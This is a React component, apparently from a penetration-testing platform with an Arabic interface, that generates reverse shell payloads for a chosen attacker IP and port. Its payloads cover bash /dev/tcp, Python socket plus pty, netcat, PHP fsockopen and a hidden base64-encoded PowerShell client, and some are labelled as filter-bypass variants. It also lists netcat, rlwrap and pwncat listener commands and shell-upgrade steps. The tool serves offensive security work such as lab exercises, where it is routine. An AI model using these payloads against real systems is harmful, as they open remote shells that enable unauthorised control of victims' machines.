import React, { useState } from 'react';
import { Terminal, Copy, Check, ShieldCheck, Zap, Sliders, Globe } from 'lucide-react';
import { TargetVariables } from '../services/storage';

interface ReverseShellBuilderProps {
  targetVars: TargetVariables;
  onUpdateVars: (vars: TargetVariables) => void;
}

export const ReverseShellBuilder: React.FC<ReverseShellBuilderProps> = ({
  targetVars,
  onUpdateVars,
}) => {
  const [ip, setIp] = useState(targetVars.attackerIp || '10.10.14.5');
  const [port, setPort] = useState(targetVars.attackerPort || '4444');
  const [shellType, setShellType] = useState<'/bin/bash' | '/bin/sh' | 'cmd.exe' | 'powershell.exe'>('/bin/bash');
  const [urlEncode, setUrlEncode] = useState(false);
  const [copiedId, setCopiedId] = useState<string | null>(null);

  const handleCopy = (text: string, id: string) => {
    navigator.clipboard.writeText(text);
    setCopiedId(id);
    setTimeout(() => setCopiedId(null), 2000);
  };

  const handleSaveToGlobal = () => {
    onUpdateVars({
      ...targetVars,
      attackerIp: ip,
      attackerPort: port,
    });
  };

  // Raw reverse shells
  const bashTcp = `bash -i >& /dev/tcp/${ip}/${port} 0>&1`;
  const bash196 = `0<&196;exec 196<>/dev/tcp/${ip}/${port}; sh <&196 >&196 2>&196`;
  const python3 = `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${ip}",${port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("${shellType}")'`;
  const ncMkfifo = `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|${shellType} -i 2>&1|nc ${ip} ${port} >/tmp/f`;
  const ncTraditional = `nc -e ${shellType} ${ip} ${port}`;
  const phpProc = `php -r '$sock=fsockopen("${ip}",${port});exec("${shellType} -i <&3 >&3 2>&3");'`;
  
  // Windows PowerShell
  const psRaw = `$client = New-Object System.Net.Sockets.TCPClient('${ip}',${port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`;
  const psEncoded = `powershell -nop -w hidden -e ${btoa(unescape(encodeURIComponent(psRaw)))}`;

  const shells = [
    { id: 'bash-tcp', name: 'Bash -i TCP (الأكثر شيوعاً في لينكس)', cmd: bashTcp, platform: 'Linux' },
    { id: 'bash-196', name: 'Bash 196 Redirection (لتجاوز الفلاتر)', cmd: bash196, platform: 'Linux' },
    { id: 'python3-pty', name: 'Python3 Socket + PTY Spawn', cmd: python3, platform: 'Cross-Platform' },
    { id: 'nc-fifo', name: 'Netcat mkfifo Pipe (متوافق مع OpenBSD netcat)', cmd: ncMkfifo, platform: 'Linux' },
    { id: 'nc-trad', name: 'Netcat Traditional (-e /bin/bash)', cmd: ncTraditional, platform: 'Linux' },
    { id: 'php-exec', name: 'PHP exec fsockopen (لثغرات الويب و LFI/RCE)', cmd: phpProc, platform: 'Web' },
    { id: 'ps-base64', name: 'PowerShell Base64 Encoded (لتخطي فلاتر الويب)', cmd: psEncoded, platform: 'Windows' },
  ];

  const listeners = [
    { id: 'nc-listen', title: 'Netcat Listener العادي', cmd: `nc -lvnp ${port}` },
    { id: 'rlwrap-listen', title: 'Netcat مع Rlwrap (لتاريخ الأسهم والتنقل)', cmd: `rlwrap nc -lvnp ${port}` },
    { id: 'pwncat-listen', title: 'Pwncat-cs Listener المتقدم', cmd: `pwncat-cs -lp ${port}` },
  ];

  return (
    <div className="space-y-6">
      {/* Banner */}
      <div className="p-5 bg-slate-900 border border-slate-800 rounded-xl space-y-4">
        <div className="flex items-center justify-between flex-wrap gap-3">
          <div className="flex items-center gap-2.5">
            <Zap className="w-5 h-5 text-amber-400" />
            <h2 className="text-base md:text-lg font-bold text-white">
              مولد القذائف العكسية وأوامر الاستماع (Reverse Shell & Listener Generator)
            </h2>
          </div>
          <button
            onClick={handleSaveToGlobal}
            className="text-xs bg-slate-800 hover:bg-slate-700 text-slate-200 px-3 py-1.5 rounded-lg border border-slate-700 transition-colors"
          >
            تثبيت هذا الـ IP كافتراضي في كامل المنصة
          </button>
        </div>

        {/* Input Parameters */}
        <div className="grid grid-cols-1 sm:grid-cols-2 md:grid-cols-4 gap-3 pt-1">
          <div>
            <label className="text-xs text-slate-400 block mb-1">عنوان IP المهاجم (LHOST):</label>
            <input
              type="text"
              value={ip}
              onChange={(e) => setIp(e.target.value)}
              className="w-full bg-slate-950 border border-slate-700 rounded-lg px-3 py-1.5 text-xs font-mono text-emerald-400 focus:outline-none focus:border-emerald-500"
              placeholder="10.10.14.X"
            />
          </div>

          <div>
            <label className="text-xs text-slate-400 block mb-1">منفذ الاستماع (LPORT):</label>
            <input
              type="text"
              value={port}
              onChange={(e) => setPort(e.target.value)}
              className="w-full bg-slate-950 border border-slate-700 rounded-lg px-3 py-1.5 text-xs font-mono text-amber-400 focus:outline-none focus:border-amber-500"
              placeholder="4444"
            />
          </div>

          <div>
            <label className="text-xs text-slate-400 block mb-1">نوع الشل (Target Shell):</label>
            <select
              value={shellType}
              onChange={(e) => setShellType(e.target.value as any)}
              className="w-full bg-slate-950 border border-slate-700 rounded-lg px-3 py-1.5 text-xs font-mono text-slate-200 focus:outline-none focus:border-emerald-500"
            >
              <option value="/bin/bash">/bin/bash (Linux)</option>
              <option value="/bin/sh">/bin/sh (POSIX)</option>
              <option value="powershell.exe">powershell.exe (Windows)</option>
              <option value="cmd.exe">cmd.exe (Windows)</option>
            </select>
          </div>

          <div className="flex items-end">
            <button
              onClick={() => setUrlEncode(!urlEncode)}
              className={`w-full py-1.5 px-3 rounded-lg border text-xs font-medium flex items-center justify-center gap-1.5 transition-colors ${
                urlEncode
                  ? 'bg-cyan-500/10 text-cyan-400 border-cyan-500/30'
                  : 'bg-slate-950 text-slate-400 border-slate-800 hover:text-white'
              }`}
            >
              <Globe className="w-3.5 h-3.5" />
              <span>{urlEncode ? 'مفعل: URL Encoding' : 'تفعيل URL Encoding'}</span>
            </button>
          </div>
        </div>
      </div>

      {/* Listeners Section */}
      <div className="space-y-3">
        <h3 className="text-xs font-bold text-white flex items-center gap-2">
          <Terminal className="w-4 h-4 text-emerald-400" />
          <span>1. أولاً: أوامر الاستماع على جهازك (Listeners):</span>
        </h3>
        <div className="grid grid-cols-1 md:grid-cols-3 gap-3">
          {listeners.map((l) => (
            <div
              key={l.id}
              className="p-3 bg-slate-900 border border-slate-800 rounded-lg space-y-2 flex flex-col justify-between"
            >
              <div className="flex items-center justify-between text-xs text-slate-300">
                <span className="font-semibold">{l.title}</span>
                <button
                  onClick={() => handleCopy(l.cmd, l.id)}
                  className="p-1 text-slate-400 hover:text-white rounded hover:bg-slate-800"
                >
                  {copiedId === l.id ? (
                    <Check className="w-3.5 h-3.5 text-emerald-400" />
                  ) : (
                    <Copy className="w-3.5 h-3.5" />
                  )}
                </button>
              </div>
              <div className="p-2 bg-slate-950 rounded font-mono text-xs text-amber-300 select-all overflow-x-auto">
                {l.cmd}
              </div>
            </div>
          ))}
        </div>
      </div>

      {/* Payloads Section */}
      <div className="space-y-3">
        <h3 className="text-xs font-bold text-white flex items-center gap-2">
          <Sliders className="w-4 h-4 text-cyan-400" />
          <span>2. ثانياً: حمولات القذيفة العكسية (Payloads):</span>
        </h3>
        <div className="space-y-3">
          {shells.map((s) => {
            const finalCmd = urlEncode ? encodeURIComponent(s.cmd) : s.cmd;
            return (
              <div
                key={s.id}
                className="p-3.5 bg-slate-900 border border-slate-800 rounded-xl space-y-2 group hover:border-slate-700 transition-colors"
              >
                <div className="flex items-center justify-between text-xs">
                  <div className="flex items-center gap-2">
                    <span className="font-bold text-white">{s.name}</span>
                    <span className="text-slate-400">·</span>
                    <span className="text-[11px] font-mono text-slate-400">{s.platform}</span>
                    {urlEncode && (
                      <>
                        <span className="text-slate-400">·</span>
                        <span className="text-[10px] text-cyan-400 font-mono">URL-Encoded</span>
                      </>
                    )}
                  </div>

                  <button
                    onClick={() => handleCopy(finalCmd, s.id)}
                    className="px-2.5 py-1 rounded bg-slate-800 hover:bg-emerald-500 hover:text-slate-950 text-slate-200 text-xs font-medium flex items-center gap-1.5 transition-colors"
                  >
                    {copiedId === s.id ? (
                      <>
                        <Check className="w-3.5 h-3.5 text-emerald-400 group-hover:text-slate-950" />
                        <span>تم النسخ!</span>
                      </>
                    ) : (
                      <>
                        <Copy className="w-3.5 h-3.5 text-slate-400 group-hover:text-slate-950" />
                        <span>نسخ الحمولة</span>
                      </>
                    )}
                  </button>
                </div>

                <div className="p-2.5 bg-slate-950 rounded-lg font-mono text-xs text-emerald-400 select-all overflow-x-auto whitespace-pre-wrap break-all">
                  {finalCmd}
                </div>
              </div>
            );
          })}
        </div>
      </div>

      {/* TTY Upgrade Cheat Sheet */}
      <div className="p-4 bg-slate-900 border border-slate-800 rounded-xl space-y-2">
        <h3 className="text-xs font-bold text-white flex items-center gap-2">
          <ShieldCheck className="w-4 h-4 text-emerald-400" />
          <span>3. ثالثاً: خطوات ترقية الشل إلى TTY كامل (Linux Shell Upgrade):</span>
        </h3>
        <p className="text-xs text-slate-400">
          بمجرد التقاط الشل، نفذ هذه الخطوات بالتسلسل للحصول على شل تفاعلي بالكامل يدعم مسح الشاشة وCtrl+C ومفاتيح الأسهم:
        </p>

        <div className="p-3 bg-slate-950 rounded-lg font-mono text-xs text-slate-300 space-y-1 select-all">
          <div>python3 -c &apos;import pty; pty.spawn(&quot;/bin/bash&quot;)&apos;</div>
          <div className="text-amber-400"># ثم اضغط على لوحة المفاتيح: Ctrl + Z لتعليق الشل</div>
          <div>stty raw -echo; fg</div>
          <div className="text-amber-400"># ثم اضغط Enter مرتين ثم اكتب:</div>
          <div>export TERM=xterm-256color</div>
          <div>stty rows 38 columns 116</div>
        </div>
      </div>
    </div>
  );
};
